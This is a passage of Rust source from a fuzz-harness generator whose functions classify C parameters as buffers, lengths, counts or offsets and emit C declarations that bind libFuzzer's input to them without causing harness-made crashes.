/// `has_raw_buffer_pair` callers so a genuine standalone struct input — one with no
/// adjacent byte buffer to be the attack surface — is still decoded normally.
fn parser_config_struct_scratch(
    c_type: &str,
    name: &str,
    registry: &TypeRegistry,
) -> Option<CParamEmission> {
    let canonical = canonical_c_type(c_type);
    // A volatile pointee is genuine aliased I/O — leave it to normal decoding.
    if canonical.split_whitespace().any(|t| t == "volatile") {
        return None;
    }
    let base = registry.pointer_base_spelling(c_type)?;
    let base = strip_cv_tokens(base.trim());
    let base = base.trim();
    if base.is_empty() {
        return None;
    }
    let shape = registry.resolve(base);
    if !matches!(shape, TypeShape::Struct { .. } | TypeShape::Union { .. }) {
        return None;
    }
    // Campaign fix (see out_param_struct_scratch): never zero-memset a callback /
    // vtable struct — NULL fn pointers cause a self-inflicted NULL-deref FP.
    if struct_has_fn_pointer_field(&shape, registry, 0) {
        return None;
    }
    let local = format!("_bhf_cfg_{name}");
    Some(CParamEmission {
        support: None,
        decl: format!("{base} {local}; memset(&{local}, 0, sizeof {local})"),
        arg: format!("&{local}"),
        c_type: format!("{base} *"),
        free: None,
    })
}

/// Drop `const`/`volatile` cv-qualifier tokens wherever they appear, so EAST-const
/// (`void const *`, `char const *`) is recognised the same as WEST-const
/// (`const void *`). Without this, an East-const buffer param fails the byte-buffer
/// check, the `(buffer, length)` pair is NOT coalesced, and `length` is fuzzed
/// INDEPENDENTLY of the buffer — handing the callee a real buffer with a much
/// larger fuzzed size, a spurious out-of-bounds read (id3tag's
/// `id3tag_load(void const* data, size_t size, ...)` read 16k from a 23-byte input).
fn strip_cv_tokens(canonical: &str) -> String {
    canonical
        .split_whitespace()
        .filter(|t| *t != "const" && *t != "volatile")
        .collect::<Vec<_>>()
        .join(" ")
}

fn is_raw_buffer_param(c_type: &str, registry: &TypeRegistry) -> bool {
    let canonical = canonical_c_type(c_type);
    let without_const = strip_cv_tokens(&canonical);
    pointer_base(&without_const).is_some_and(is_byte_buffer_base)
        || registry_resolves_to_byte_pointer(c_type, registry)
        || type_model::win32_byte_pointer_typedef(c_type).is_some()
}

/// Campaign #9: an integer in/out pointer that the callee uses as an index/cursor
/// to walk a sibling byte buffer (qoi_read_32's `int *p`, used as `bytes[(*p)++]`).
/// Fuzzing `*p` full-range against the Size-bounded buffer is a guaranteed heap-OOB
/// on short/0-byte input — the real caller seeds a valid offset (typically 0). Pin
/// the storage to 0; a pure out-param the callee overwrites is equally correct.
/// Only a single-level NON-const pointer to a NON-byte integer scalar: a byte/char
/// pointer is a buffer/string handled elsewhere, and a `const` pointer is a
/// read-only input array left to the standard decoder.
fn integer_index_out_pointer(c_type: &str, name: &str) -> Option<CParamEmission> {
    let canonical = canonical_c_type(c_type);
    if is_const_pointer_type(&canonical) {
        return None;
    }
    let base = pointer_base(&canonical)?;
    if !is_nonbyte_integer_scalar_base(base) {
        return None;
    }
    let storage = format!("_bhf_out_{name}");
    Some(CParamEmission {
        support: None,
        decl: format!("{base} {storage} = ({base})0; {base} *{name} = &{storage}"),
        arg: name.to_owned(),
        c_type: format!("{base} *"),
        free: None,
    })
}

/// An integer scalar base that is NOT a byte/char (those are buffers/strings). The
/// set mirrors `out_pointer_decoder`'s recognised integer bases minus the byte
/// kinds, so an index/cursor out-pointer is recognised but a `char *`/`uint8_t *`
/// buffer is not.
fn is_nonbyte_integer_scalar_base(base: &str) -> bool {
    matches!(
        base,
        "int"
            | "signed int"
            | "unsigned"
            | "unsigned int"
            | "long"
            | "signed long"
            | "unsigned long"
            | "long long"
            | "signed long long"
            | "unsigned long long"
            | "size_t"
            | "ssize_t"
            | "short"
            | "signed short"
            | "unsigned short"
            | "int16_t"
            | "uint16_t"
            | "int32_t"
            | "uint32_t"
            | "int64_t"
            | "uint64_t"
    )
}

fn is_output_buffer_param(c_type: &str, registry: &TypeRegistry) -> bool {
    let canonical = canonical_c_type(c_type);
    if is_const_pointer_type(&canonical) {
        return false;
    }
    pointer_base(&canonical).is_some_and(is_byte_buffer_base)
        || registry_resolves_to_byte_pointer(c_type, registry)
}

fn is_length_param(c_type: &str) -> bool {
    // Conservative: only count `size_t`, `ssize_t`, plain `int`, `unsigned`,
    // `long`, `unsigned long` as length-shaped neighbors. Fixed-width ints
    // like `uint32_t` are often flag bitmaps, not lengths - leave them to the
    // standalone decoder.
    let canonical = canonical_c_type(c_type);
    let without_const = canonical.trim_start_matches("const ").trim();
    is_length_scalar_base(without_const)
}

fn is_length_pointer_param(c_type: &str) -> bool {
    let canonical = canonical_c_type(c_type);
    if canonical.starts_with("const ") {
        return false;
    }
    pointer_base(&canonical).is_some_and(is_length_scalar_base)
}

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum ByteDoublePointerKind {
    Input,
    Output,
}

fn byte_double_pointer_kind(c_type: &str) -> Option<ByteDoublePointerKind> {
    let canonical = canonical_c_type(c_type);
    let stars = canonical
        .split_whitespace()
        .filter(|token| *token == "*")
        .count();
    if stars != 2 {
        return None;
    }
    let tokens: Vec<&str> = canonical
        .split_whitespace()
        .filter(|token| *token != "*" && *token != "const" && *token != "volatile")
        .collect();
    let base = tokens.join(" ");
    if !is_byte_buffer_base(&base) || base == "void" {
        return None;
    }
    if canonical.split_whitespace().any(|token| token == "const") {
        Some(ByteDoublePointerKind::Input)
    } else {
        Some(ByteDoublePointerKind::Output)
    }
}

fn looks_like_stream_count_cursor_pair(length: &CParameter, cursor: &CParameter) -> bool {
    let len = length.name.to_ascii_lowercase();
    let ptr = cursor.name.to_ascii_lowercase();
    let count_shape = !looks_like_offset_name(&length.name)
        && (len.contains("avail")
            || len.contains("remain")
            || len.contains("size")
            || len.contains("length")
            || len.contains("count"));
    let cursor_shape = ptr.contains("next")
        || ptr.contains("cursor")
        || ptr.contains("input")
        || ptr.contains("output")
        || ptr.ends_with("_in")
        || ptr.ends_with("_out");
    count_shape && cursor_shape
}

fn pair_stream_count_byte_cursor(
    length: &CParameter,
    cursor: &CParameter,
) -> (CParamEmission, CParamEmission) {
    let kind =
        byte_double_pointer_kind(&cursor.c_type).expect("caller checked byte double-pointer shape");
    let len_type = emit_c_type(&length.c_type);
    let len_base = pointer_base(&canonical_c_type(&length.c_type))
        .expect("caller checked length pointer")
        .to_owned();
    let len_name = &length.name;
    let cursor_type = canonical_c_type(&cursor.c_type);
    let cursor_name = &cursor.name;
    let len_storage = format!("_bhf_stream_{len_name}");

    match kind {
        ByteDoublePointerKind::Input => {
            let inner_type = cursor_type
                .strip_suffix(" *")
                .expect("double pointer has outer star")
                .trim();
            let ptr_storage = format!("_bhf_stream_{cursor_name}");
            let len_emission = CParamEmission {
                support: None,
                decl: format!(
                    "{len_base} {len_storage} = ({len_base})Size; {len_type} {len_name} = &{len_storage}"
                ),
                arg: len_name.to_owned(),
                c_type: len_type,
                free: None,
            };
            let cursor_emission = CParamEmission {
                support: None,
                decl: format!(
                    "{inner_type} {ptr_storage} = ({inner_type})Data; {cursor_type} {cursor_name} = &{ptr_storage}"
                ),
                arg: cursor_name.to_owned(),
                c_type: cursor_type,
                free: None,
            };
            (len_emission, cursor_emission)
        }
        ByteDoublePointerKind::Output => {
            let inner_type = cursor_type
                .strip_suffix(" *")
                .expect("double pointer has outer star")
                .trim();
            let cap = format!("_bhf_cap_{cursor_name}");
            let buffer = format!("_bhf_buf_{cursor_name}");
            let ptr_storage = format!("_bhf_stream_{cursor_name}");
            let len_emission = CParamEmission {
                support: None,
                decl: format!(
                    "size_t {cap} = Size <= (1024 * 1024) ? (size_t)Size + 65536 : (1024 * 1024 + 65536); \
                     {inner_type} {buffer} = ({inner_type})malloc({cap} ? {cap} : 1); \
                     {len_base} {len_storage} = ({len_base})({buffer} ? {cap} : 0); {len_type} {len_name} = &{len_storage}"
                ),
                arg: len_name.to_owned(),
                c_type: len_type,
                free: None,
            };
            let cursor_emission = CParamEmission {
                support: None,
                decl: format!(
                    "{inner_type} {ptr_storage} = {buffer}; {cursor_type} {cursor_name} = &{ptr_storage}"
                ),
                arg: cursor_name.to_owned(),
                c_type: cursor_type,
                free: Some(format!("free({buffer})")),
            };
            (len_emission, cursor_emission)
        }
    }
}

fn is_byte_buffer_base(base: &str) -> bool {
    matches!(
        base,
        "char" | "uint8_t" | "unsigned char" | "void" | "int8_t" | "Bytef" | "Byte"
    )
}

pub(crate) fn registry_resolves_to_byte_pointer(c_type: &str, registry: &TypeRegistry) -> bool {
    matches!(
        registry.resolve(c_type),
        TypeShape::Pointer(inner)
            if matches!(*inner, TypeShape::Scalar(ScalarKind::U8 | ScalarKind::I8))
    )
}

/// True when `c_type` resolves (through project typedefs) to an integer scalar of
/// length/count shape (`size_t`, `cgltf_size`, ...). The name-based
/// [`is_length_param`] misses project size typedefs (`cgltf_size` -> `size_t`),
/// so a (typed output array, count) pair went undetected: the array was sized to
/// ONE element while the count was fuzzed huge — a spurious stack-buffer-overflow
/// (`cgltf_element_read_float` wrote `element_size` floats into a 1-float `out`).
pub(crate) fn registry_resolves_to_length(c_type: &str, registry: &TypeRegistry) -> bool {
    matches!(
        registry.resolve(c_type),
        TypeShape::Scalar(
            ScalarKind::I16
                | ScalarKind::U16
                | ScalarKind::I32
                | ScalarKind::U32
                | ScalarKind::I64
                | ScalarKind::U64
        )
    )
}

/// A pointer to a COMPLETE, non-byte element type (`jsmntok_t *`, `int32_t *`,
/// `float *`) — i.e. an ARRAY of elements, distinct from a byte buffer (handled
/// by is_raw_buffer_param) and from a `T **` output slot. Pairs with a trailing
/// element-count param: synthesising the pointer and the count INDEPENDENTLY
/// hands the callee a 1-element fabricated array with a huge fuzzed count, so it
/// indexes far out of bounds — a spurious heap/stack-buffer-overflow that is an
/// isolation artifact, not a real bug (jsmn_parse's `jsmntok_t *tokens,
/// num_tokens`; libde265 printBlk). The element must be a known aggregate or a
/// non-byte scalar so `calloc(count, sizeof(*p))` is sound; an opaque/forward
/// handle or `T **` falls through to the standalone decoder.
pub(crate) fn is_typed_array_pointer(c_type: &str, registry: &TypeRegistry) -> bool {
    match registry.resolve(c_type) {
        TypeShape::Pointer(inner) => match *inner {
            TypeShape::Struct { .. } | TypeShape::Union { .. } | TypeShape::Enum { .. } => true,
            // Numeric-element array, but NOT a byte buffer (that is the raw-buffer
            // case) and NOT a NUL-terminated string.
            TypeShape::Scalar(k) => !matches!(k, ScalarKind::U8 | ScalarKind::I8),
            _ => false,
        },
        _ => false,
    }
}

/// True when a parameter name reads like an element count for a sibling array
/// (`num_tokens`, `count`, `nmemb`, `n`). Gate for the typed-array pairing so a
/// `(SomeStruct *out, int flags)` signature — pointer followed by a non-count
/// int — is left to the standalone decoders instead of being mis-paired.
///
/// Every pairing that binds a parameter to the input length or to a buffer's
/// capacity requires this, so an offset-, index- or position-shaped name never
/// qualifies, even when part of it looks like a count (`lenOffset`,
/// `start_len`). Binding `offset` in `copy_at(src, offset, size)` to `Size`
/// pointed every read one past the end of the input: a crash the harness
/// caused, not the target.
///
/// Markers are matched on the name's words (see [`name_words`]), not as
/// substrings, so `account`, `caps`, `silent` and `enum_x` are not counts, and
/// a name whose last word is clearly not a length (`account_id`, `count_mode`,
/// `size_flags`) never is.
pub(crate) fn looks_like_count_name(name: &str) -> bool {
    if looks_like_offset_name(name) {
        return false;
    }
    // Win32's bare byte and character counts (`const BYTE *pb, DWORD cb`). A
    // callback named `cb` never gets here: every pairing checks first that the
    // parameter's type is a length type, which a function pointer is not.
    if matches!(name, "cb" | "cch" | "pcb" | "pcch") {
        return true;
    }
    let words: Vec<String> = name_words(name)
        .into_iter()
        .map(|word| {
            word.trim_end_matches(|c: char| c.is_ascii_digit())
                .to_owned()
        })
        .filter(|word| !word.is_empty())
        .collect();
    let Some(last) = words.last() else {
        return false;
    };
    if is_non_count_word(last) {
        return false;
    }
    if has_hungarian_count_prefix(name) {
        return true;
    }
    // `n`/`nr` are counts on their own (`size_t n`) or ahead of a plural noun
    // (`nBytes`, `n_items`, `nr_pages`). After another word they are usually an
    // index (`bit_nr`), and ahead of a singular one a Hungarian integer
    // (`nValue`).
    if matches!(words[0].as_str(), "n" | "nr") && (words.len() == 1 || is_plural_word(last)) {
        return true;
    }
    // `n`/`num` ahead of a singular element noun is a count too (`nElem`,
    // `nMemb`, `num_entry`), and so is `number of` ahead of a plural
    // (`numberOfElements`, `number_of_bytes`).
    if words.len() == 2 && matches!(words[0].as_str(), "n" | "num") && is_element_noun(last) {
        return true;
    }
    if words.len() >= 3 && words[0] == "number" && words[1] == "of" && is_plural_word(last) {
        return true;
    }
    if words.iter().any(|word| is_count_word(word)) {
        return true;
    }
    // The words run together, as an unsplit name would be (`nElem` read as
    // `nelem`, `nMatch` as `nmatch`).
    words.len() > 1 && is_count_word(&words.concat())
}

/// A singular noun for one element of a buffer or array, which `n`/`num`
/// ahead of it turns into an element count (`nElem`, `nTok`, `numEntry`).
fn is_element_noun(word: &str) -> bool {
    matches!(
        word,
        "elem" | "memb" | "item" | "tok" | "entry" | "rec" | "el" | "char" | "byte"
    )
}

/// One lower-case name word that marks a length or element count: `len`,
/// `size`, `count`, `capacity`, `bytes` and words ending in them (`srclen`,
/// `bufsize`, `linecount`, `nbytes`), the `sz`/`siz` abbreviations (`bufsz`,
/// `bufsiz`), `cnt`, OpenSSL's `inl`/`outl`, and the run-together element
/// counts (`nmemb`, `nitems`, `nelem`, `numbytes`).
fn is_count_word(word: &str) -> bool {
    const SUFFIXES: &[&str] = &[
        "len", "length", "size", "sz", "siz", "count", "cnt", "cap", "capacity", "bytes", "nbyte",
    ];
    const NOT_COUNTS: &[&str] = &["account", "discount", "viscount", "resize"];
    if NOT_COUNTS.iter().any(|w| word.ends_with(w)) {
        return false;
    }
    if SUFFIXES.iter().any(|suffix| word.ends_with(suffix)) {
        return true;
    }
    if matches!(
        word,
        "num" | "numel" | "inl" | "outl" | "argc" | "avail" | "remain" | "remaining"
    ) {
        return true;
    }
    // `numbytes`, `numitems`: `num` run together with a plural noun. `number`
    // on its own is usually a value, not a count.
    if word.len() > 4 && word.starts_with("num") && is_plural_word(word) && word != "numbers" {
        return true;
    }
    ["nmemb", "nitem", "nelem", "ntok", "nbyte", "nmatch"]
        .iter()
        .any(|prefix| word.starts_with(prefix))
}

/// A word that names something other than a length when it ends a parameter
/// name: `account_id`, `count_mode`, `size_flags`, `line`, `bit`.
fn is_non_count_word(word: &str) -> bool {
    matches!(
        word,
        "id" | "ids" | "flag" | "flags" | "mode" | "type" | "kind" | "line" | "bit" | "status"
    )
}

/// A lower-case word that reads as an English plural (`bytes`, `items`,
/// `pages`) rather than a singular ending in `s` (`address`, `status`, `axis`).
fn is_plural_word(word: &str) -> bool {
    word.len() > 2
        && word.ends_with('s')
        && !word.ends_with("ss")
        && !word.ends_with("us")
        && !word.ends_with("is")
}

/// Win32 Hungarian byte and character counts (`cbData`, `cchName`) and their
/// pointer forms (`pcbData`, `pcchName`, `lpcbData`). The prefix must be
/// followed by an upper-case letter, so `cbor` is not a count. (The bare
/// `cb`/`cch` are matched on their own in [`looks_like_count_name`].)
fn has_hungarian_count_prefix(name: &str) -> bool {
    ["cb", "cch", "pcb", "pcch", "lpcb", "lpcch"]
        .iter()
        .any(|prefix| {
            name.strip_prefix(prefix)
                .and_then(|rest| rest.chars().next())
                .is_some_and(|c| c.is_ascii_uppercase())
        })
}

/// True when a parameter name reads like a position inside a buffer rather than
/// its length: an offset, index, cursor position, start or skip count.
pub(crate) fn looks_like_offset_name(name: &str) -> bool {
    name_words(name).iter().any(|word| {
        matches!(
            word.as_str(),
            "off" | "offs" | "ofs" | "position" | "start" | "begin" | "skip"
        ) || word.ends_with("offset")
            || word.ends_with("index")
            || word.ends_with("idx")
            || word.ends_with("pos")
    })
}

/// Split an identifier into lower-case words at `_`/non-alphanumeric
/// separators and camelCase boundaries (`srcOffset` -> `src`, `offset`).
fn name_words(name: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut prev_lower = false;
    for c in name.chars() {
        if !c.is_ascii_alphanumeric() {
            if !current.is_empty() {
                words.push(std::mem::take(&mut current));
            }
            prev_lower = false;
            continue;
        }
        if c.is_ascii_uppercase() && prev_lower && !current.is_empty() {
            words.push(std::mem::take(&mut current));
        }
        prev_lower = c.is_ascii_lowercase() || c.is_ascii_digit();
        current.push(c.to_ascii_lowercase());
    }
    if !current.is_empty() {
        words.push(current);
    }
    words
}

/// True when a parameter name reads like a data BUFFER (`buf`, `data`, `src`,
/// `input`, ...). Supporting evidence for the reverse `(length, buffer)` and
/// output-buffer pairings. It is never enough on its own to bind the FOLLOWING
/// integer to the input length: `src` says nothing about whether the next
/// parameter is a length or an offset.
pub(crate) fn looks_like_buffer_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    matches!(
        n.as_str(),
        "buf"
            | "buffer"
            | "data"
            | "src"
            | "source"
            | "in"
            | "input"
            | "ptr"
            | "p"
            | "s"
            | "str"
            | "string"
            | "bytes"
            | "text"
            | "msg"
            | "message"
            | "content"
            | "payload"
            | "mem"
            | "raw"
    ) || n.contains("buf")
        || n.contains("data")
        || n.ends_with("src")
        || n.ends_with("str")
        || n.contains("bytes")
        || n.contains("input")
}

fn is_length_scalar_base(base: &str) -> bool {
    matches!(
        base,
        "size_t"
            | "ssize_t"
            | "int"
            | "unsigned"
            | "unsigned int"
            | "long"
            | "unsigned long"
            | "uLong"
            | "uLongf"
            | "uInt"
            | "z_size_t"
            | "mz_ulong"
    )
}

fn canonical_c_type(c_type: &str) -> String {
    c_type
        .replace('*', " * ")
        .split_whitespace()
        .map(|token| if token == "z_const" { "const" } else { token })
        .filter(|token| !matches!(*token, "FAR" | "ZEXPORT" | "ZEXTERN"))
        .collect::<Vec<_>>()
        .join(" ")
}

fn emit_c_type(c_type: &str) -> String {
    c_type
        .replace('*', " * ")
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

fn pointer_base(c_type: &str) -> Option<&str> {
    c_type
        .strip_suffix(" *")
        .map(str::trim)
        .filter(|base| !base.contains('*'))
}

fn is_const_pointer_type(canonical_c_type: &str) -> bool {
    pointer_base(canonical_c_type)
        .is_some_and(|base| base.split_whitespace().any(|token| token == "const"))
}

/// Emit a `(buf_ptr, length)` pair backed by the fuzz input.
///
/// A `const` buffer is read-only, so it aliases libFuzzer's `Data+Size` span
/// directly (nothing to free). A *non-const* buffer may be written by the
/// callee — and writing into libFuzzer's `Data` aborts the run
/// ("fuzz target overwrites its const input", which left every such target
/// at 0 fuzz executions, e.g. cwalk's `cwk_path_join(..., char *buffer,
/// size_t buffer_size)`). So allocate a writable buffer with output headroom
/// and seed it with the fuzz bytes, keeping input/in-out buffers fuzz-driven
/// while output buffers have room to write.
/// A NUL-terminated-mode marker in an enum member name (utf8proc's
/// `UTF8PROC_NULLTERM`): a flag value that makes the callee IGNORE its length
/// argument and read the buffer until a NUL byte. Matched on the UPPER-cased name
/// so casing variants are covered; the markers are specific enough that a benign
/// collision is implausible.
fn enum_member_is_nul_terminated_marker(member: &str) -> bool {
    let u = member.to_ascii_uppercase();
    [
        "NULLTERM",
        "NUL_TERM",
        "NULTERM",
        "NUL_TERMINATED",
        "NULL_TERMINATED",
        "ZEROTERM",
        "ZERO_TERM",
        "ZERO_TERMINATED",
    ]
    .iter()
    .any(|m| u.contains(m))
}

/// True when the function takes an enum/flags PARAMETER whose enum carries a
/// NUL-terminated-mode value (so a fuzzed `options` can select "read until NUL,
/// ignoring the length"). This is the precise, non-regressing gate for #468: only
/// such a function's const input buffer is NUL-terminated; every other
/// length-delimited parser keeps the zero-copy, ASan-redzone-backed `(T*)Data`.
fn function_selects_nul_terminated_mode(
    params: &[CParameter],
    type_defs: &[c_parser::CTypeDefs],
) -> bool {
    // Enum tags that carry a NUL-term marker (`utf8proc_option_t`).
    let mut nul_enums: std::collections::HashSet<&str> = std::collections::HashSet::new();
    for defs in type_defs {
        for e in &defs.enums {
            if e.members
                .iter()
                .any(|m| enum_member_is_nul_terminated_marker(m))
            {
                nul_enums.insert(e.name.as_str());
            }
        }
    }
    if nul_enums.is_empty() {
        return false;
    }
    // A typedef may alias the param's type to `enum X` (`typedef enum X Y`).
    let resolve_to_enum = |name: &str| -> Option<String> {
        for defs in type_defs {
            for t in &defs.typedefs {
                if t.name == name {
                    return Some(
                        t.underlying
                            .trim()
                            .trim_start_matches("enum ")
                            .trim()
                            .to_owned(),
                    );
                }
            }
        }
        None
    };
    params.iter().any(|p| {
        // Strip const/pointer/`enum ` decoration to the bare type tag.
        let base = p
            .c_type
            .replace('*', " ")
            .replace("const", " ")
            .replace("enum", " ");
        let base = base.split_whitespace().next_back().unwrap_or("");
        nul_enums.contains(base)
            || resolve_to_enum(base).is_some_and(|e| nul_enums.contains(e.as_str()))
    })
}

fn pair_buffer_length(
    buffer: &CParameter,
    length: &CParameter,
    nul_terminate: bool,
) -> (CParamEmission, CParamEmission) {
    let buf_type = emit_c_type(&buffer.c_type);
    let buf_name = &buffer.name;
    let len_name = &length.name;
    let len_type = emit_c_type(&length.c_type);

    if is_const_pointer_type(&canonical_c_type(&buffer.c_type)) {
        // #468: when the function exposes a NUL-terminated MODE (a sibling enum
        // flag like `UTF8PROC_NULLTERM` that makes the callee ignore the length and
        // read until a NUL), the raw libFuzzer `Data` span — which is NOT
        // NUL-terminated — would be over-read. Pass a NUL-terminated COPY: a
        // length-delimited read sees the same `Size` bytes (the trailing NUL is
        // never reached), and a NUL-mode read stops at `[Size]`. Done ONLY for such
        // functions; every other const input buffer keeps the zero-copy
        // `(T*)Data`, whose ASan redzone at `[Size]` still catches a genuine
        // over-read past the declared length (no real-bug-detection regression).
        if nul_terminate {
            let copy = format!("_bhf_ntbuf_{buf_name}");
            let copy_len = format!("_bhf_ntlen_{buf_name}");
            let buf_decl = format!(
                "size_t {copy_len} = Size <= (1024 * 1024) ? (size_t)Size : (1024 * 1024); \
                 char *{copy} = (char *)malloc({copy_len} + 1); \
                 if ({copy}) {{ if ({copy_len}) memcpy({copy}, Data, {copy_len}); {copy}[{copy_len}] = 0; }} \
                 {buf_type} {buf_name} = ({buf_type}){copy}"
            );
            let buf_emission = CParamEmission {
                support: None,
                decl: buf_decl,
                arg: buf_name.to_owned(),
                c_type: buf_type,
                free: Some(format!("free({copy})")),
            };
            let len_emission = CParamEmission {
                support: None,
                decl: format!("{len_type} {len_name} = ({len_type})({copy} ? {copy_len} : 0)"),
                arg: len_name.to_owned(),
                c_type: len_type,
                free: None,
            };
            return (buf_emission, len_emission);
        }
        let buf_decl = format!("{buf_type} {buf_name} = ({buf_type})Data");
        let buf_emission = CParamEmission {
            support: None,
            decl: buf_decl,
            arg: buf_name.to_owned(),
            c_type: buf_type,
            free: None,
        };
        let len_emission = CParamEmission {
            support: None,
            decl: format!("{len_type} {len_name} = ({len_type})Size"),
            arg: len_name.to_owned(),
            c_type: len_type,
            free: None,
        };
        return (buf_emission, len_emission);
    }

    let cap_name = format!("_bhf_cap_{buf_name}");
    // A pointer typedef (`LPCBYTE`, `typedef const BYTE *cbytes_t`) hides
    // whether the bytes are const: write and free the copy through `(void *)`
    // so a const pointee compiles too.
    let buf_ref = if buf_type.contains('*') {
        buf_name.to_owned()
    } else {
        format!("(void *){buf_name}")
    };
    let buf_decl = format!(
        "size_t {cap_name} = Size <= (1024 * 1024) ? (size_t)Size : (1024 * 1024); \
         {buf_type} {buf_name} = ({buf_type})malloc({cap_name} ? {cap_name} : 1); \
         if ({buf_name} && {cap_name}) memcpy({buf_ref}, Data, {cap_name})"
    );
    let buf_emission = CParamEmission {
        support: None,
        decl: buf_decl,
        arg: buf_name.to_owned(),
        c_type: buf_type,
        free: Some(format!("free({buf_ref})")),
    };
    let len_emission = CParamEmission {
        support: None,
        decl: format!("{len_type} {len_name} = ({len_type})({buf_name} ? {cap_name} : 0)"),
        arg: len_name.to_owned(),
        c_type: len_type,
        free: None,
    };
    (buf_emission, len_emission)
}

/// Emit a `(typed_array, element_count)` pair: allocate `count` zero-initialised
/// elements and pass that same `count`, so the callee's array and its declared
/// length agree. `T *p = calloc(n, sizeof *p)` is the idiomatic sizing (works for
/// `const` elements; the `(void *)` free cast drops the const). The count is
/// drawn from the cursor — not the libFuzzer `Data` span — so this pairing does
/// NOT consume `Data`/`Size` and may apply more than once per harness.
fn pair_typed_array_count(
    array: &CParameter,
    count: &CParameter,
    registry: &TypeRegistry,
    limits: DecoderLimits,
) -> (CParamEmission, CParamEmission) {
    let arr_type = emit_c_type(&array.c_type);
    let arr_name = &array.name;
    let count_type = emit_c_type(&count.c_type);
    let count_name = &count.name;
    let n_name = format!("_bhf_n_{arr_name}");
    let elements = typed_array_elements(array, registry, limits);

    let arr_decl = format!(
        "size_t {n_name} = bhf_bounded_length(&Cur, 0, 64); \
         {arr_type} {arr_name} = ({arr_type})calloc({n_name} ? {n_name} : 1, sizeof(*{arr_name})){}",
        elements_decl(elements.as_ref())
    );
    let arr_emission = CParamEmission {
        support: elements.as_ref().and_then(|e| e.support.clone()),
        decl: arr_decl,
        arg: arr_name.to_owned(),
        c_type: arr_type,
        free: Some(elements_free(
            elements.as_ref(),
            format!("free((void *){arr_name})"),
        )),
    };

    let count_decl =
        format!("{count_type} {count_name} = ({count_type})({arr_name} ? {n_name} : 0)");
    let count_emission = CParamEmission {
        support: None,
        decl: count_decl,
        arg: count_name.to_owned(),
        c_type: count_type,
        free: None,
    };
    (arr_emission, count_emission)
}

/// The element type of a typed array `c_type` (`T *`, or a pointer typedef
/// to `T`) without its qualifiers, as its storage and its elements' decoders
/// spell it; `None` when the registry cannot spell it.
pub(crate) fn typed_array_element_type(c_type: &str, registry: &TypeRegistry) -> Option<String> {
    let elem = registry.pointer_base_spelling(c_type)?;
    let elem = elem
        .split_whitespace()
        .filter(|token| !matches!(*token, "const" | "volatile"))
        .collect::<Vec<_>>()
        .join(" ");
    (!elem.is_empty()).then_some(elem)
}

/// How the elements of the typed array `array`, `_bhf_n_<array>` of them, are
/// decoded from the input once it is allocated: each as a lone value of its
/// type is (see [`crate::c_decoders::typed_array_element_decode`]).
fn typed_array_elements(
    array: &CParameter,
    registry: &TypeRegistry,
    limits: DecoderLimits,
) -> Option<crate::c_decoders::ElementDecode> {
    let elem = typed_array_element_type(&array.c_type, registry)?;
    crate::c_decoders::typed_array_element_decode(
        &array.name,
        &elem,
        &format!("_bhf_n_{}", array.name),
        registry,
        false,
        limits,
    )
}

/// `"; "` and the element decoders' statements, to follow a typed array's
/// allocation, or nothing when its elements stay zeroed.
pub(crate) fn elements_decl(elements: Option<&crate::c_decoders::ElementDecode>) -> String {
    elements.map_or_else(String::new, |elements| format!("; {}", elements.decl))
}

/// A typed array's cleanup: what its elements own, then the array itself.
pub(crate) fn elements_free(
    elements: Option<&crate::c_decoders::ElementDecode>,
    free_array: String,
) -> String {
    match elements.and_then(|elements| elements.cleanup.as_deref()) {
        Some(cleanup) => format!("{cleanup}; {free_array}"),
        None => free_array,
    }
}

/// The decl of a typed array whose storage its preceding count's decl
/// declares (`size_t nmatch, T *pmatch`), with `_bhf_n_<array>` its length.
pub(crate) const BACKING_ARRAY_DECL: &str = "/* backing array declared with its preceding count */";

/// Reverse-order counterpart of [`pair_typed_array_count`]: `(count, T *array)`.
/// The first emission owns both declarations because the generated call argument
/// list must retain source order; the second carries the array argument and its
/// cleanup without redeclaring the storage.
fn pair_reverse_typed_array_count(
    count: &CParameter,
    array: &CParameter,
    registry: &TypeRegistry,
    limits: DecoderLimits,
) -> (CParamEmission, CParamEmission) {
    let (arr, count) = pair_typed_array_count(array, count, registry, limits);
    (
        CParamEmission {
            support: arr.support,
            decl: format!("{}; {}", arr.decl, count.decl),
            ..count
        },
        CParamEmission {
            support: None,
            decl: BACKING_ARRAY_DECL.to_owned(),
            ..arr
        },
    )
}

/// Emit a `(char **strings, count)` pair: allocate `count` decoded NUL-terminated
/// strings into a `[const] char *[]` and pass that same `count`, so the callee's
/// array and its length agree (cJSON `cJSON_CreateStringArray`). Draws the count
/// from the cursor, not `Data`/`Size`.
fn pair_string_array_count(
    array: &CParameter,
    count: &CParameter,
) -> (CParamEmission, CParamEmission) {
    let is_const = crate::c_decoders::char_double_pointer_constness(&array.c_type).unwrap_or(true);
    let elem = if is_const { "const char" } else { "char" };
    let arr_name = &array.name;
    let count_type = emit_c_type(&count.c_type);
    let count_name = &count.name;
    let n = format!("_bhf_n_{arr_name}");
    let actual = format!("_bhf_count_{arr_name}");
    let i = format!("_bhf_i_{arr_name}");

    let arr_decl = format!(
        "size_t {n} = bhf_bounded_length(&Cur, 0, 16); \
         {elem} **{arr_name} = ({elem} **)calloc({n} ? {n} : 1, sizeof({elem} *)); \
         size_t {actual} = 0; \
         for (size_t {i} = 0; {arr_name} && {i} < {n}; ++{i}) {{ \
             {arr_name}[{i}] = bhf_c_string(&Cur, 256); \
             if (!{arr_name}[{i}]) break; \
             {actual}++; \
         }}"
    );
    let arr_emission = CParamEmission {
        support: None,
        decl: arr_decl,
        arg: arr_name.to_owned(),
        c_type: format!("{elem} **"),
        free: Some(format!(
            "if ({arr_name}) {{ for (size_t {i} = 0; {i} < {n}; ++{i}) free((void *){arr_name}[{i}]); free((void *){arr_name}); }}"
        )),
    };
    let count_decl = format!("{count_type} {count_name} = ({count_type}){actual}");
    let count_emission = CParamEmission {
        support: None,
        decl: count_decl,
        arg: count_name.to_owned(),
        c_type: count_type,
        free: None,
    };
    (arr_emission, count_emission)
}

fn looks_like_plural_file_path_name(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    name.contains("filenames")
        || name.contains("file_names")
        || name == "files"
        || name.ends_with("_files")
        || name == "paths"
        || name.ends_with("_paths")
}

/// Decode a NULL-terminated vector of file paths as one fuzz-backed temp file.
/// Supports both narrow and wide public path APIs; the generated temp path is
/// ASCII, so widening its bytes is locale-independent.
